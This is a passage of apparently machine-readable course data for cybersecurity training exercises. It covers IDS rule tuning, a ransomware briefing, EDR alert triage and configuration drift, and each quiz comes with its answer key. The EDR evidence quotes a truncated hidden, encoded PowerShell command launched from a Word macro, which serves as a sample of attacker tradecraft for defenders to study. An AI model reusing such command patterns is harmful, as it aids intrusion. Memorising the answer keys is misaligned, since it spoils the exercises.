          "Zone | Subnet | Notes\nInternet edge | n/a | One firewall; one 1 Gbps link to the internet provider\nDMZ | 10.20.10.0/24 | Public web shop (nginx and PHP); no other web software\nStaff VLAN | 10.20.20.0/24 | 60 workstations, a printer and phones\nServer VLAN | 10.20.30.0/24 | File server, SSH-managed jump host 10.20.30.10, database server 10.20.30.20\nSecurity VLAN | 10.20.40.0/24 | Vulnerability scanner 10.20.40.50 (weekly scans), management network for the sensors\nAll internal VLANs meet at one core switch behind the firewall.",
      },
      {
        id: "rule",
        title: "The contractor's rule",
        kind: "log",
        body:
          "alert tcp any any -> any any (msg:\"LOCAL password seen\"; content:\"password\"; sid:1000009; rev:1;)\n\nSuricata variable $HOME_NET is set to 10.20.0.0/16 in suricata.yaml.",
      },
      {
        id: "alerts",
        title: "Alert summary from the one-day trial (sample output)",
        kind: "log",
        body:
          "$ jq -r 'select(.event_type==\"alert\") | .alert.signature' eve.json | sort | uniq -c | sort -rn | head -10\n   3980 SCAN Port scan from 10.20.40.50 (vulnerability scanner)\n   1420 WEB-APP Apache Tomcat manager login attempt to 10.20.10.5\n    610 SSH Repeated failed logins to 10.20.30.10 from one external address\n      3 SERVER Database 10.20.30.20 port 5432 reached from a host that is not an app server\n\n$ grep -E \"capture.kernel_(packets|drops)\" stats.log | tail -2\ncapture.kernel_packets   | Total | 88412907\ncapture.kernel_drops     | Total | 21640318",
      },
    ],
    parts: [
      {
        id: "start-mode",
        kind: "single",
        lesson: 1,
        prompt: "Ben does not want to block anything he does not understand. How should the new system start?",
        options: [
          { id: "a", label: "As an IDS on a copy of the traffic, watching alerts for weeks, then switching only well-understood, high-confidence rules to blocking." },
          { id: "b", label: "As an inline IPS on the internet link with every rule set to drop, to stop attacks from day one." },
          { id: "c", label: "As an IPS in the staff VLAN only, because staff cannot be blocked by mistake." },
          { id: "d", label: "As an IDS forever, because blocking is never a good idea." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: many teams start in detection mode, watch the alerts for weeks and only move well-understood, high-confidence rules to blocking. Turning on blocking for every rule on day one is a common way to block a business application, and an inline device in a critical path needs a failure plan.",
      },
      {
        id: "truths",
        kind: "multi",
        lesson: 1,
        prompt: "Which statements about the new sensors are true? Choose all that apply.",
        options: [
          { id: "inline", label: "An inline IPS that fails or is overloaded can block legitimate traffic, so fail open or fail closed must be chosen deliberately." },
          { id: "copy", label: "An IDS watches a copy of the traffic, so it cannot stop an attack or break traffic if it fails." },
          { id: "quiet", label: "A quiet sensor may simply be seeing nothing useful, so \"no alerts\" does not mean \"no attacks\"." },
          { id: "tls", label: "A network sensor can read the content of any HTTPS request without extra work." },
          { id: "replace", label: "Once the IDS is running, the firewall rules are no longer needed." },
        ],
        answer: ["inline", "copy", "quiet"],
        explanation:
          "Lesson 1: an IDS works on a copy and cannot block; an IPS sits inline and so carries failure risk; silence can mean the sensor sees nothing. Encrypted traffic hides content from a network sensor unless it is decrypted at a proxy or gateway, and the IDS complements the firewall rather than replacing it.",
      },
      {
        id: "methods",
        kind: "table",
        lesson: 2,
        prompt: "Pick the detection approach that best fits each example Ben listed.",
        columns: ["Example", "Approach"],
        rows: [
          { id: "exploit", label: "A known exploit string appears in a request to the web shop", cells: [{ id: "exploit", column: "Approach" }] },
          { id: "printer", label: "The printer, which never sends data out, suddenly sends gigabytes to an unknown host", cells: [{ id: "printer", column: "Approach" }] },
          { id: "smb", label: "One workstation tries 200 internal SMB connections in two minutes", cells: [{ id: "smb", column: "Approach" }] },
        ],
        options: [
          { id: "signature", label: "Signature: match a pattern of a known attack" },
          { id: "anomaly", label: "Anomaly: depart from a learned normal" },
          { id: "behaviour", label: "Behavioural: a pattern of activity over several events" },
          { id: "reputation", label: "Reputation feed only: a list of bad addresses" },
        ],
        answer: { exploit: "signature", printer: "anomaly", smb: "behaviour" },
        explanation:
          "Lesson 2: a signature fits a known exploit string; an anomaly check fits a device that has never sent data out and now does; a behavioural check fits one host contacting many internal hosts quickly, a pattern that often goes with malware spreading. Layering the approaches covers more than any one alone.",
      },
      {
        id: "rule-flaws",
        kind: "multi",
        lesson: 3,
        prompt: "Read the contractor's rule. Which problems will make it unreliable? Choose all that apply.",
        options: [
          { id: "broad", label: "The content match \"password\" is a single common word, so it will fire constantly." },
          { id: "raw", label: "It matches raw packets instead of a protocol field such as the HTTP request body, so it is less precise." },
          { id: "any", label: "It uses any and any for both addresses instead of $HOME_NET and $EXTERNAL_NET, so it ignores which direction matters." },
          { id: "sid", label: "The sid 1000009 is too high; local rules must use values below 1000000." },
          { id: "arrow", label: "The -> direction is wrong; it should be <> for a rule that reads traffic." },
        ],
        answer: ["broad", "raw", "any"],
        explanation:
          "Lesson 3: very broad content matches fire constantly, matching a protocol field is more precise than matching raw packets, and address variables such as $HOME_NET and $EXTERNAL_NET keep a rule about the right traffic. Local rules should use SIDs of 1000000 or higher, so 1000009 is fine, and -> (source to destination) is correct for a rule about one direction.",
      },
      {
        id: "header",
        kind: "table",
        lesson: 3,
        prompt:
          "Ben's team wants a rule that alerts when a host in the home network makes a DNS request for the test name canary.example.test. Complete the rule by picking what goes in each part.",
        columns: ["Part of the rule", "Value"],
        rows: [
          { id: "action", label: "Action (alert only, no blocking yet)", cells: [{ id: "action", column: "Value" }] },
          { id: "proto", label: "Protocol", cells: [{ id: "proto", column: "Value" }] },
          { id: "source", label: "Source address", cells: [{ id: "source", column: "Value" }] },
          { id: "field", label: "Where to look for the name", cells: [{ id: "field", column: "Value" }] },
        ],
        options: [
          { id: "alert", label: "alert" },
          { id: "drop", label: "drop" },
          { id: "dns", label: "dns" },
          { id: "tcp", label: "tcp" },
          { id: "homenet", label: "$HOME_NET" },
          { id: "external", label: "$EXTERNAL_NET" },
          { id: "dnsquery", label: "dns.query; content:\"canary.example.test\"" },
          { id: "anycontent", label: "content:\"canary\" in any packet" },
        ],
        answer: { action: "alert", proto: "dns", source: "homenet", field: "dnsquery" },
        explanation:
          "Lesson 3: the header is action, protocol, source, port, direction, destination, port. Use alert while you are only watching, the dns protocol, $HOME_NET for the internal source, and a protocol field modifier such as dns.query with a specific content value, which is faster and gives fewer false positives than a broad match on raw packets.",
      },
      {
        id: "placement",
        kind: "label",
        lesson: 4,
        prompt:
          "Mark where the first sensors should go. Pick the right label for each numbered spot on the network picture.",
        diagram: {
          title: "Northwind network",
          nodes: [
            { id: "internet", label: "Internet", x: 8, y: 50 },
            { id: "firewall", label: "Firewall", x: 28, y: 50 },
            { id: "core", label: "Core switch", x: 52, y: 50 },
            { id: "dmz", label: "DMZ web shop", x: 28, y: 14 },
            { id: "servers", label: "Server VLAN", x: 78, y: 18 },
            { id: "staff", label: "Staff VLAN", x: 78, y: 50 },
            { id: "security", label: "Security VLAN", x: 78, y: 84 },
          ],
          links: [
            ["internet", "firewall"],
            ["firewall", "dmz"],
            ["firewall", "core"],
            ["core", "servers"],
            ["core", "staff"],
            ["core", "security"],
          ],
          spots: [
            { id: "s1", x: 40, y: 44 },
            { id: "s2", x: 66, y: 28 },
            { id: "s3", x: 66, y: 52 },
            { id: "s4", x: 66, y: 76 },
          ],
        },
        options: [
          { id: "behind", label: "Tap or mirror behind the firewall, to see what got past it" },
          { id: "serversspan", label: "Mirror of the server VLAN, to see east-west traffic to the file and database servers" },
          { id: "staffspan", label: "Mirror of the staff VLAN, to see workstations reaching out and sideways" },
          { id: "mgmt", label: "Sensor management traffic, on its own protected network" },
          { id: "outside", label: "Only a sensor on the internet side of the firewall" },
        ],
        answer: { s1: "behind", s2: "serversspan", s3: "staffspan", s4: "mgmt" },
        explanation:
          "Lesson 4: place sensors behind the perimeter firewall, in front of the server VLAN and at key internal boundaries, because most intrusions are visible in east-west traffic after the first foothold. Sensor management traffic belongs on a separate, protected network because a sensor holds a copy of everything it sees. A sensor only on the internet side does not cover the network.",
      },
      {
        id: "drops",
        kind: "single",
        lesson: 4,
        prompt:
          "The trial's stats.log shows capture.kernel_drops at 21,640,318 against 88,412,907 packets. What does that tell Ben, and what should he do?",
        options: [
          { id: "a", label: "The sensor is dropping about a quarter of the traffic it is shown, so it is overloaded or fed too much; mirror less or give it more capacity before trusting it." },
          { id: "b", label: "Nothing; drops are normal and only matter on an inline IPS." },
          { id: "c", label: "The rules are too precise; add more broad content matches." },
          { id: "d", label: "The switch is blocking attacks, so the network is safe." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: a steadily rising drop count means the sensor is overloaded or badly tuned, and a sensor that drops packets misses attacks. Mirroring too many VLANs onto one monitoring port is a common cause. About a quarter lost (21.6 of 88.4 million) is too many to trust the sensor.",
      },
      {
        id: "tune",
        kind: "table",
        lesson: 5,
        prompt:
          "For each of the trial's alerts, pick the narrowest sensible tuning action.",
        columns: ["Alert", "Action"],
        rows: [
          { id: "scan", label: "3,980 port scan alerts, all from the vulnerability scanner 10.20.40.50", cells: [{ id: "scan", column: "Action" }] },
          { id: "tomcat", label: "1,420 Tomcat manager login attempts; the DMZ runs nginx and PHP and no Tomcat", cells: [{ id: "tomcat", column: "Action" }] },
          { id: "ssh", label: "610 repeated failed SSH logins in bursts from one external address", cells: [{ id: "ssh", column: "Action" }] },
          { id: "db", label: "3 alerts for database 10.20.30.20 reached from a host that is not an app server", cells: [{ id: "db", column: "Action" }] },
        ],
        options: [
          { id: "suppress", label: "Suppress that rule for source 10.20.40.50 only" },
          { id: "disable", label: "Disable the rule: it is for software that is not run here" },
          { id: "threshold", label: "Threshold: one alert per source every 60 seconds" },
          { id: "raise", label: "Keep it and raise its priority" },
          { id: "range", label: "Suppress the rule for all of 10.20.0.0/16" },
          { id: "all", label: "Disable the whole rule set until the alerts are quieter" },
        ],
        answer: { scan: "suppress", tomcat: "disable", ssh: "threshold", db: "raise" },
        explanation:
          "Lesson 5: prefer narrow changes. Suppress the known scanner address for that rule only; disable a rule for software you do not run; threshold a rule so a burst gives one alert; and keep, and raise the priority of, the alerts about something you care about, such as unexpected access to a database server. Suppressing a whole range, or turning rules off wholesale, can hide a real attack.",
      },
      {
        id: "tuning-steps",
        kind: "order",
        lesson: 5,
        prompt: "Put the tuning work for each noisy rule in a sensible order.",
        items: [
          { id: "record", label: "Write the change in a tuning record: what, why, who approved and when" },
          { id: "choose", label: "Choose the narrowest change that fixes the noise, such as a suppression for one source" },
          { id: "rank", label: "Find which rules fire most, with a count of alerts per rule" },
          { id: "replay", label: "Replay a saved capture through the sensor in a lab and compare alerts before and after" },
          { id: "check", label: "Ask whether the traffic is really harmless, expected here, or the rule badly written" },
          { id: "revisit", label: "Put a date in the calendar to review the tuning and look for silent rules" },
        ],
        answer: ["rank", "check", "choose", "replay", "record", "revisit"],
        explanation:
          "Lesson 5: start by finding the rules that fire most, then ask whether each is harmless, expected or badly written. Choose the narrowest change, test its effect on a saved capture, then record it so the work can be reviewed. Finally, put the tuning on a schedule, because networks and rule sets change and old suppressions can hide new attacks.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "malware-and-ransomware-defence",
    slug: "brief-the-team-on-ransomware",
    ticket: {
      id: "REQ-4013",
      title: "Brief the Team on Ransomware",
      priority: "Normal",
      from: "Aisha Rahman, Operations Director",
      request:
        "After the hospital ransomware story, brief the team on how it spreads and what we already do to limit it. Use the incident timeline and our control review to build the briefing.",
      requirements: [
        "Use the evidence on this page: the news summary, the incident timeline and our control review.",
        "Complete all five parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "news",
        title: "News summary: the hospital incident",
        kind: "note",
        body:
          "A regional hospital (not a customer of ours) lost access to patient records and scheduling for nine days.\nHow it began: a staff member opened a fake invoice attached to an email.\nWhat followed: the attackers used remote desktop to move between servers, copied patient data to an outside server, then switched off the antivirus on the file servers.\nThe night before the outage: the backup server, which sat in the hospital's main domain, was wiped.\nThe outcome: files on 300 machines were encrypted at 02:00, and the attackers threatened to publish the stolen data unless a ransom was paid.",
      },
      {
        id: "timeline",
        title: "Hospital incident timeline (from the public report)",
        kind: "table",
        body:
          "Day | Event\nDay 1 | Fake invoice opened; a small program (a loader) runs and fetches more software\nDay 2 | New scheduled task created on the staff PC so the loader survives a reboot\nDay 4 | New administrator account created; logons at 03:10\nDay 6 | Large transfer of files to an outside server\nDay 7 | Security tools stopped; shadow copies deleted; backup server wiped; encryption starts at 02:00",
      },
      {
        id: "controls",
        title: "Our control review (Northgate Supplies)",
        kind: "table",
        body:
          "Control | Risk removed | Effort | Current state\nOffline backups | High | Medium | Copies on a server in our domain; never restored\nMFA on remote access | High | Low | Missing on the VPN\nPatch internet-facing systems | High | Medium | Monthly\nApplication allowlisting | High | High | None\nAwareness training | Medium | Low | Yearly",
      },
    ],
    parts: [
      {
        id: "types",
        kind: "table",
        lesson: 1,
        prompt:
          "The incident report names four pieces of malware or behaviour. For each one, pick the family that fits best.",
        columns: ["Behaviour in the report", "Family"],
        rows: [
          { id: "invoice", label: "A file that pretends to be a real invoice and runs only because the user opens it", cells: [{ id: "invoice", column: "Family" }] },
          { id: "loader", label: "A small program that only fetches the next piece of software", cells: [{ id: "loader", column: "Family" }] },
          { id: "encrypt", label: "Software that locks files and demands payment", cells: [{ id: "encrypt", column: "Family" }] },
          { id: "copy", label: "Software that collects stored passwords and session cookies", cells: [{ id: "copy", column: "Family" }] },
        ],
        options: [
          { id: "trojan", label: "Trojan" },
          { id: "dropper", label: "Loader or dropper" },
          { id: "ransomware", label: "Ransomware" },
          { id: "infostealer", label: "Infostealer" },
          { id: "worm", label: "Worm" },
          { id: "rootkit", label: "Rootkit" },
        ],
        answer: { invoice: "trojan", loader: "dropper", encrypt: "ransomware", copy: "infostealer" },
        explanation:
          "Lesson 1: a trojan pretends to be something useful and needs the user to run it. A loader or dropper only delivers a second stage. Ransomware encrypts data for payment, and an infostealer collects saved passwords and cookies. A worm would spread by itself, and a rootkit hides itself, and neither is described in the report.",
      },
      {
        id: "paths",
        kind: "multi",
        lesson: 2,
        prompt:
          "Which infection paths does our own control review suggest we are exposed to? Choose all that apply.",
        options: [
          { id: "phishing", label: "Phishing: staff open attachments, and training happens only once a year" },
          { id: "remote", label: "An exposed remote service: the VPN has no multi-factor authentication" },
          { id: "patch", label: "Unpatched vulnerabilities: internet-facing systems are patched only monthly" },
          { id: "usb", label: "Removable media: a USB drive found in the car park" },
          { id: "supply", label: "A supply chain compromise: a tampered vendor update" },
        ],
        answer: ["phishing", "remote", "patch"],
        explanation:
          "Lesson 2: phishing, exposed remote access and unpatched flaws are the paths our control table shows weaknesses against. The review mentions neither found USB drives nor vendor updates, so those are not supported by this evidence. Always tie a path to a control that should have caught it, not only to the person who clicked.",
      },
      {
        id: "persistence",
        kind: "multi",
        lesson: 3,
        prompt:
          "On Day 2 the attackers made sure the loader would survive a reboot. Which places should a defender check for this kind of persistence on a Windows PC? Choose all that apply.",
        options: [
          { id: "tasks", label: "Scheduled tasks (event ID 4698 records a new one)" },
          { id: "runkeys", label: "The Run and RunOnce registry keys, and the Startup folder" },
          { id: "services", label: "Services (event ID 7045 records a new one)" },
          { id: "fonts", label: "The list of installed fonts" },
          { id: "wallpaper", label: "The desktop wallpaper setting" },
        ],
        answer: ["tasks", "runkeys", "services"],
        explanation:
          "Lesson 3: Windows persistence usually lives in the Run keys, the Startup folder, scheduled tasks, services and WMI subscriptions. Deleting the malware file but leaving the scheduled task is a common mistake, because the task restores it. Fonts and wallpaper are not auto-start locations.",
      },
      {
        id: "warnings",
        kind: "order",
        lesson: 4,
        prompt:
          "Put the hospital events in the order a ransomware intrusion normally unfolds, from first foothold to the ransom note. This shows how many days of warning there were.",
        items: [
          { id: "encrypt", label: "Files on 300 machines are encrypted and a ransom note appears" },
          { id: "loader", label: "A fake invoice is opened and a loader runs" },
          { id: "defences", label: "Security tools are stopped, shadow copies are deleted and the backup server is wiped" },
          { id: "admin", label: "A new administrator account is created and used at 03:10" },
          { id: "theft", label: "A large transfer of patient data goes to an outside server" },
        ],
        answer: ["loader", "admin", "theft", "defences", "encrypt"],
        explanation:
          "Lesson 4: a typical intrusion goes from initial access, to privilege escalation and lateral movement, to data theft for double extortion, to disabling defences and removing recovery, and last of all to encryption. Encryption came six days after the first foothold, and every earlier stage was a chance to detect the attack.",
      },
      {
        id: "rank",
        kind: "table",
        lesson: 5,
        prompt:
          "Aisha wants to know what to do first. For each control, pick the recommendation that follows from the control review: do it first as a quick win, plan it as larger work, or keep it as it is.",
        columns: ["Control", "Recommendation"],
        rows: [
          { id: "mfa", label: "MFA on remote access (high value, low effort, missing on the VPN)", cells: [{ id: "mfa", column: "Recommendation" }] },
          { id: "backups", label: "Offline backups (high value, but copies sit in our domain and were never restored)", cells: [{ id: "backups", column: "Recommendation" }] },
          { id: "allow", label: "Application allowlisting (high value, high effort, none today)", cells: [{ id: "allow", column: "Recommendation" }] },
          { id: "training", label: "Awareness training (medium value, low effort, yearly)", cells: [{ id: "training", column: "Recommendation" }] },
        ],
        options: [
          { id: "now", label: "Quick win: do it first" },
          { id: "restore", label: "Do it now: move a copy offline or immutable and test a restore" },
          { id: "plan", label: "Plan it as larger work" },
          { id: "more", label: "Keep it and add an easy way to report suspicious email, without blame" },
          { id: "drop", label: "Drop it: it cannot help" },
        ],
        answer: { mfa: "now", backups: "restore", allow: "plan", training: "more" },
        explanation:
          "Lesson 5: do the high-value, low-effort fix first, which is MFA on remote access. Backups in the same domain can be deleted along with everything else, so keep one copy offline or immutable and test a restore, as the hospital's wiped backup server shows. Allowlisting is strong but takes effort, so plan it. Training stays, with easy no-blame reporting, because awareness alone is never the only control.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "antivirus-and-endpoint-detection-and-response",
    slug: "triage-an-endpoint-alert",
    ticket: {
      id: "INC-4014",
      title: "Triage an Endpoint Alert",
      priority: "High",
      from: "SOC Queue (auto-generated), reviewed by Aisha Rahman",
      request:
        "The EDR flagged an unusual process on a sales laptop. Read the alert and process tree, decide whether it is malicious, contain the host if needed, and record what you checked.",
      requirements: [
        "Use the evidence on this page: the alert, the process tree and the endpoint context.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "alert",
        title: "EDR alert",
        kind: "log",
        body:
          "Alert: Suspicious PowerShell launched by Office application\nSeverity: Medium\nHost: SAL-LT-07 (sales laptop)   User: sam.okoye\nTime (UTC): 09:12:41\nProcess: powershell.exe   Parent: WINWORD.EXE\nCommand line: powershell.exe -nop -w hidden -enc SQBFAFgA...\nTechnique: T1059.001 PowerShell\nAction taken by the agent: none (detect only)",
      },
      {
        id: "tree",
        title: "Process tree for SAL-LT-07",
        kind: "log",
        body:
          "explorer.exe\n └─ WINWORD.EXE  \"Quote_Q4.docm\"\n     └─ powershell.exe -nop -w hidden -enc SQBFAFgA...\n         └─ rundll32.exe  C:\\Users\\sam.okoye\\AppData\\Local\\Temp\\x.dll\n             └─ connection to 203.0.113.23:443 (first time seen in this company)",
      },
      {
        id: "context",
        title: "Endpoint context",
        kind: "table",
        body:
          "Item | Detail\nUser role | Sales; no administrator tasks, no change ticket open for this laptop\nFile source | Quote_Q4.docm arrived by email from an outside sender 8 minutes earlier\nx.dll | Unsigned; created 09:12:44; seen on no other machine\nAgent state | Healthy, tamper protection on\nOther devices | 3 other staff received the same email",
      },
    ],
    parts: [
      {
        id: "suspicious",
        kind: "multi",
        lesson: 3,
        prompt: "Which details in the process tree make this alert suspicious? Choose all that apply.",
        options: [
          { id: "parent", label: "A Word document started a PowerShell process" },
          { id: "cmd", label: "The command line is encoded and hides its window (-enc, -w hidden)" },
          { id: "path", label: "A DLL in a user's Temp folder was run by rundll32.exe" },
          { id: "outbound", label: "The DLL's process made an outbound connection to an address never seen before" },
          { id: "severity", label: "The alert's severity label is Medium" },
          { id: "explorer", label: "explorer.exe is at the top of the tree" },
        ],
        answer: ["parent", "cmd", "path", "outbound"],
        explanation:
          "Lesson 3: an Office program should not spawn a shell, an encoded hidden command line and a library run from a Temp folder are classic signs, and a first-time outbound connection completes the staging pattern. The severity label is not evidence (a Medium alert can start a serious attack), and explorer.exe starting Word is normal.",
      },
      {
        id: "decision",
        kind: "single",
        lesson: 3,
        prompt: "Using the evidence and the context, what is your decision?",
        options: [
          { id: "tp", label: "True positive: real malicious activity. Escalate and contain." },
          { id: "fp", label: "False positive: the user is in sales, so a macro document is normal." },
          { id: "btp", label: "Benign true positive: an authorised test. Close the alert." },
          { id: "wait", label: "Wait to see whether the alert repeats before deciding." },
        ],
        answer: "tp",
        explanation:
          "Lesson 3: the chain from an emailed document to hidden encoded PowerShell, an unsigned DLL in Temp and a new outbound connection is a true positive. There is no change ticket or test to make it benign, and context here (an outside email, three other recipients) points the other way.",
      },
      {
        id: "notes",
        kind: "table",
        lesson: 3,
        prompt: "Complete the triage note: for each field, pick the entry that belongs in it.",
        columns: ["Entry"],
        rows: [
          { id: "decision", label: "Decision", cells: [{ id: "decision", column: "Entry" }] },
          { id: "evidence", label: "Evidence", cells: [{ id: "evidence", column: "Entry" }] },
          { id: "next", label: "Next", cells: [{ id: "next", column: "Entry" }] },
        ],
        options: [
          { id: "tp", label: "True positive" },
          { id: "chain", label: "Word to hidden encoded PowerShell to Temp DLL to outbound 443" },
          { id: "isolate", label: "Isolate host, preserve evidence, notify the incident lead" },
          { id: "sev", label: "Severity was Medium" },
          { id: "close", label: "Close as noise" },
        ],
        answer: { decision: "tp", evidence: "chain", next: "isolate" },
        explanation:
          "Lesson 3: the decision and the evidence are the deliverable. Record what you checked as a chain, not the severity label, and say the next step so the incident lead can pick it up.",
      },
      {
        id: "containment",
        kind: "single",
        lesson: 4,
        prompt: "The agent only detected. What should you do to the laptop first?",
        options: [
          { id: "a", label: "Isolate it in the EDR console so it keeps its link to the EDR service but cannot reach other systems." },
          { id: "b", label: "Power it off and reimage it straight away." },
          { id: "c", label: "Ask Sam to delete the document and keep working." },
          { id: "d", label: "Run a full antivirus scan and, if clean, leave the laptop online." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: isolation stops the attacker reaching out or moving sideways while you can still investigate. Powering off or reimaging destroys memory and other volatile evidence, and a clean scan does not undo what has already run.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 4,
        prompt: "Put these evidence steps in order, following the order of volatility and the lesson's guidance.",
        items: [
          { id: "package", label: "Pull the EDR investigation package (processes, connections, autoruns, event logs) and record its hash" },
          { id: "isolate", label: "Isolate the host in the EDR console" },
          { id: "user", label: "Reset Sam's password and revoke sessions" },
          { id: "sweep", label: "Search other devices for the DLL hash and the outbound address" },
          { id: "tell", label: "Tell Sam to stop using the laptop and leave it powered on" },
        ],
        answer: ["isolate", "tell", "package", "user", "sweep"],
        explanation:
          "Lesson 4: contain first, tell the user to leave the machine powered and untouched, collect volatile data through the investigation package (recording a hash for chain of custody), then deal with the account and check for the same indicators elsewhere. Three other staff got the same email, so the sweep matters.",
      },
      {
        id: "tuning",
        kind: "single",
        lesson: 5,
        prompt:
          "Later, a finance team's signed macro add-in, FinanceReports.xlam, causes the same \"Office spawns script host\" alert 212 times in 30 days. What is the best tuning change?",
        options: [
          { id: "a", label: "Exclude only that signed add-in on the Finance group's devices, with an owner, an approver and a 90-day review." },
          { id: "b", label: "Exclude all of C:\\Users so the noise stops." },
          { id: "c", label: "Switch the rule off for every device." },
          { id: "d", label: "Exclude every .xlam and .docm file everywhere." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: keep exclusions as narrow as possible, name one signed binary and one group, and give every exclusion an owner, a reason, an approval and a review date. Broad exclusions such as a whole profile folder become hiding places, and tuning is meant to improve accuracy, not just cut the alert count.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "secure-configuration-management",
    slug: "stop-configuration-drift",
    ticket: {
      id: "CHG-4015",
      title: "Stop Configuration Drift",
      priority: "Normal",
      from: "Ines Duarte, Infrastructure Manager",
      request:
        "Servers built from one image have drifted apart. Define the baseline and a way to spot and fix drift.",
      requirements: [
        "Use the evidence on this page: Ines's note, the drift scan report and the exception request.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Ines's note",
        kind: "email",
        body:
          "Subject: Three web servers, three different servers\n\nHi,\nWe built WEB-01, WEB-02 and WEB-03 from the same image last spring. A scan this week shows they no longer match, and WEB-02 is the worst. Nobody can tell me who changed what. I want one written baseline, a way to build servers so they start right, a way to catch drift, and a clear route for the odd system that cannot follow the rules.\nThanks, Ines",
      },
      {
        id: "scan",
        title: "Weekly drift scan (Ubuntu Server benchmark checks)",
        kind: "table",
        body:
          "Server | Checks | Passed | Failed | Top finding\nWEB-01 | 120 | 118 | 2 | SSH password login enabled\nWEB-02 | 120 | 97 | 23 | Audit logging off; new local admin 'tmpfix'\nWEB-03 | 120 | 119 | 1 | Telnet client installed\nNote | Servers built since the spring image are not in the scan scope",
      },
      {
        id: "exception",
        title: "Exception request from the sales team",
        kind: "email",
        body:
          "Subject: Please leave port 8080 open on WEB-03\n\nOur vendor's quoting tool only works on TCP 8080 and the baseline blocks it. We need it open from the sales subnet, 192.0.2.0/24. We do not know how long the vendor will take to fix it.\nThanks, Sales Operations",
      },
    ],
    parts: [
      {
        id: "cause",
        kind: "single",
        lesson: 1,
        prompt: "Three servers from one image now differ. What is the most likely root cause, and what does it call for?",
        options: [
          { id: "a", label: "Drift: manual changes with no defined standard or record. It calls for a written baseline and a process, not blame on one administrator." },
          { id: "b", label: "A new software vulnerability in the image. It calls for waiting for a vendor patch." },
          { id: "c", label: "Normal behaviour; identical builds always diverge and nothing can be done." },
          { id: "d", label: "A mistake by one person, who should be removed from the team." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: systems drift through quick fixes and installs nobody records, and misconfiguration is usually a process problem, not a person problem. Without a defined standard every admin builds a slightly different server.",
      },
      {
        id: "benchmark",
        kind: "single",
        lesson: 2,
        prompt: "Which is the best starting point for the web servers' baseline?",
        options: [
          { id: "a", label: "Write a baseline from scratch, since published guides are not trusted." },
          { id: "b", label: "The CIS Benchmark for Ubuntu Linux that matches the installed release, Level 1 first, tailored and tested." },
          { id: "c", label: "The CIS Benchmark for Microsoft Windows Server, because it is the most popular." },
          { id: "d", label: "Apply every Level 2 recommendation to production at once." },
        ],
        answer: "b",
        explanation:
          "Lesson 2: start from a published standard that matches the operating system and version, begin with Level 1, then tailor and test. Level 2 can reduce functionality, and a benchmark for the wrong operating system is a common mistake.",
      },
      {
        id: "baseline",
        kind: "table",
        lesson: 2,
        prompt: "Complete the baseline decisions for the web servers. Pick the setting for each control.",
        columns: ["Control", "Setting"],
        rows: [
          { id: "ssh", label: "SSH root login", cells: [{ id: "ssh", column: "Setting" }] },
          { id: "telnet", label: "Telnet client package", cells: [{ id: "telnet", column: "Setting" }] },
          { id: "audit", label: "Audit logging", cells: [{ id: "audit", column: "Setting" }] },
        ],
        options: [
          { id: "no", label: "Not permitted" },
          { id: "absent", label: "Removed" },
          { id: "on", label: "Enabled" },
          { id: "default", label: "Leave at vendor default" },
        ],
        answer: { ssh: "no", telnet: "absent", audit: "on" },
        explanation:
          "Lesson 2 and Lesson 3: the baseline records a decision for each control. Root login over SSH is set to no, the telnet package is removed (the same two examples the Ansible tasks enforce), and audit logging stays on. Vendor defaults are for ease of setup, not for your risk.",
      },
      {
        id: "image",
        kind: "multi",
        lesson: 3,
        prompt: "Which practices belong in the golden-image build? Choose all that apply.",
        options: [
          { id: "baseline", label: "Apply the baseline, patch and test the image before use" },
          { id: "version", label: "Version the image and keep the build files in version control" },
          { id: "rebuild", label: "Rebuild the image regularly, for example monthly or after significant patches" },
          { id: "access", label: "Limit who can change the image library and hash or sign images" },
          { id: "keys", label: "Bake in the admin password and an SSH private key so new servers are ready" },
          { id: "hand", label: "Hand-build a server \"just this once\" when the image is slow" },
        ],
        answer: ["baseline", "version", "rebuild", "access"],
        explanation:
          "Lesson 3: a golden image is hardened, patched and tested, versioned, rebuilt regularly and protected from tampering. Secrets must never be baked into an image because every copy carries them, and hand-built servers create the very differences you are trying to avoid.",
      },
      {
        id: "method",
        kind: "table",
        lesson: 4,
        prompt: "Match each drift problem to the best detective method.",
        columns: ["Need", "Method"],
        rows: [
          { id: "pass", label: "A pass or fail list of settings against the benchmark", cells: [{ id: "pass", column: "Method" }] },
          { id: "files", label: "An alert when /etc/passwd or a critical file changes", cells: [{ id: "files", column: "Method" }] },
          { id: "check", label: "A report of what the build tooling would change, without changing it", cells: [{ id: "check", column: "Method" }] },
        ],
        options: [
          { id: "scan", label: "Compliance scan (for example OpenSCAP or CIS-CAT)" },
          { id: "fim", label: "File integrity monitoring (for example AIDE)" },
          { id: "dry", label: "Configuration management run in check mode" },
          { id: "pen", label: "Wait for a user to report a problem" },
        ],
        answer: { pass: "scan", files: "fim", check: "dry" },
        explanation:
          "Lesson 4: compliance scans produce a pass or fail list, file integrity monitoring alerts when critical files change, and a configuration management run in check mode (for example ansible-playbook --check --diff) reports what it would change.",
      },
      {
        id: "triage",
        kind: "single",
        lesson: 4,
        prompt: "Using the scan report, what should happen first?",
        options: [
          { id: "a", label: "Investigate WEB-02 first: find out who changed what and when, and send the new local admin 'tmpfix' and the logging change to the security team." },
          { id: "b", label: "Auto-remediate all three servers at once in production, since the failures are only drift." },
          { id: "c", label: "Ignore the report; scanners are always red." },
          { id: "d", label: "Rebuild WEB-01 first because it failed the fewest checks." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: treat the server that differs the most as an investigation first. Logging switched off and an unexplained new local administrator can also be signs of compromise, so they go to the security team. Auto-remediating untested on production can break a service, and ignoring a noisy scanner hides real problems.",
      },
      {
        id: "schedule",
        kind: "multi",
        lesson: 4,
        prompt: "Which should be part of the drift-check plan? Choose all that apply.",
        options: [
          { id: "risk", label: "Scan frequency set by risk: critical systems daily, others weekly or monthly" },
